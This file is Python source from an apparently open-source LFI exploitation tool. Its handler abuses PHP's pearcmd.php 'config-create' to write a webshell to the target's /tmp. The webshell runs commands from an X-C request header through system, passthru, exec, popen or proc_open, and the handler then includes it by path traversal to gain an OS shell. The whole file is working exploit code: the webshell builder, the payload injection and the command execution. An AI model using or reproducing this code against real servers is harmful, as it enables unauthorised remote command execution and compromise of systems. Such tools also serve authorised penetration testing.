# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

from lib.techniques.base import combine_injection
from lib.tamper import apply_tampers
from lib.logger import random_string
from lib.os_shell.base import BaseRceHandler


class PearcmdHandler(BaseRceHandler):

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._shell_path = None
        self._shell_include_path = None
        self._pearcmd_path = self.finding.extra.get('pearcmd_path', '')
        self._shell_dir = self.finding.extra.get('shell_dir', '/tmp')
        self._pearcmd_depth = self.finding.move

    def _lfi_path(self, abs_path):
        depth = self._pearcmd_depth
        ext = self.config.suffix_ext
        if self.config.found_absolute or not depth:
            path = abs_path
        else:
            import re as _re
            rel = _re.sub(r'^[A-Za-z]:[\\/]', '', abs_path).lstrip('/')
            path = '../' * depth + rel
        if ext and path.endswith(ext):
            path = path[:-len(ext)]
        return path

    @staticmethod
    def _pearcmd_webshell(prefix_marker, suffix_marker,
                          func_name):
        """Build a pearcmd-compatible webshell using <?= short tags."""
        cmd_expr = "$_SERVER['HTTP_X_C']"
        if func_name in ('passthru', 'system'):
            exec_tag = f'<?={func_name}({cmd_expr})?>'
        elif func_name == 'shell_exec':
            exec_tag = f'<?=shell_exec({cmd_expr})?>'
        elif func_name == 'exec':
            exec_tag = (
                f'<?php exec({cmd_expr},$o);'
                f'echo implode(chr(10),$o);?>')
        elif func_name == 'popen':
            exec_tag = (
                f'<?=stream_get_contents('
                f'popen({cmd_expr},"r"))?>')
        elif func_name == 'proc_open':
            exec_tag = (
                f'<?php $p=proc_open({cmd_expr},'
                f'array(1=>array("pipe","w"),'
                f'2=>array("pipe","w")),$ps);'
                f'echo stream_get_contents($ps[1]);'
                f'proc_close($p);?>')
        else:
            exec_tag = f'<?={func_name}({cmd_expr})?>'
        return (f'<?="{prefix_marker}"?>'
                f'{exec_tag}'
                f'<?="{suffix_marker}"?>')

    def setup(self):
        if not self._pearcmd_path:
            self.logger.debug(
                "pearcmd: no pearcmd_path in finding metadata")
            return False

        for func_name in self._get_available_exec_funcs():
            shell_name = f'bttea_os_{random_string()}.php'
            self._shell_path = f'{self._shell_dir}/{shell_name}'
            self._shell_include_path = self._lfi_path(
                self._shell_path)

            php_code = self._pearcmd_webshell(
                self.prefix_marker, self.suffix_marker,
                func_name)

            argv_part = (f'+config-create+/{php_code}'
                         f'+{self._shell_path}')

            self.logger.debug(
                f"writing os-shell webshell to "
                f"{self._shell_path} ({func_name})")

            resp = self._send_pearcmd(argv_part)
            if resp == 'Q':
                return False
            if resp is None:
                self.logger.debug(
                    "pearcmd config-create returned no response")
                continue

            test_marker = random_string()
            output = self.execute(f'echo {test_marker}')
            if output and test_marker in output:
                self._exec_func = func_name
                self.logger.info(
                    f'pearcmd os-shell using {func_name}()',
                    bold=True)
                return True

            self.logger.debug(
                f'{func_name}: webshell test failed')
            self.execute(f'rm -f {self._shell_path}')

        self._shell_path = None
        self._shell_include_path = None
        return False

    def cleanup(self):
        if self._shell_path:
            self.logger.debug(
                f"removing webshell at {self._shell_path}")
            self.execute(f'rm -f {self._shell_path}')

    def execute(self, cmd):
        if not self._shell_include_path:
            return None

        resp = self._send_lfi(
            self._shell_include_path,
            extra_headers={'X-C': cmd})

        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)

    def _send_pearcmd(self, argv_part):
        """Send a pearcmd request with argv appended to query."""
        cfg = self.config
        pearcmd_path = self._pearcmd_path
        full_payload = cfg.prefix + pearcmd_path + cfg.suffix
        full_payload = apply_tampers(cfg.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        if self.finding.http_method == 'GET':
            if '?' in test_case:
                test_case += '&' + argv_part
            else:
                test_case += '?' + argv_part
            self.logger.payload(test_case)
            return self.client.send_request(url_override=test_case)
        else:
            target = cfg.target.parsed_url
            query = target.query.replace('*', '')
            if query:
                url = (f'{target.protocol}://{target.netloc}'
                       f'{target.uri}?{query}&{argv_part}')
            else:
                url = (f'{target.protocol}://{target.netloc}'
                       f'{target.uri}?{argv_part}')
            self.logger.payload(test_case)
            return self.client.send_request(
                url_override=url, post_override=test_case)
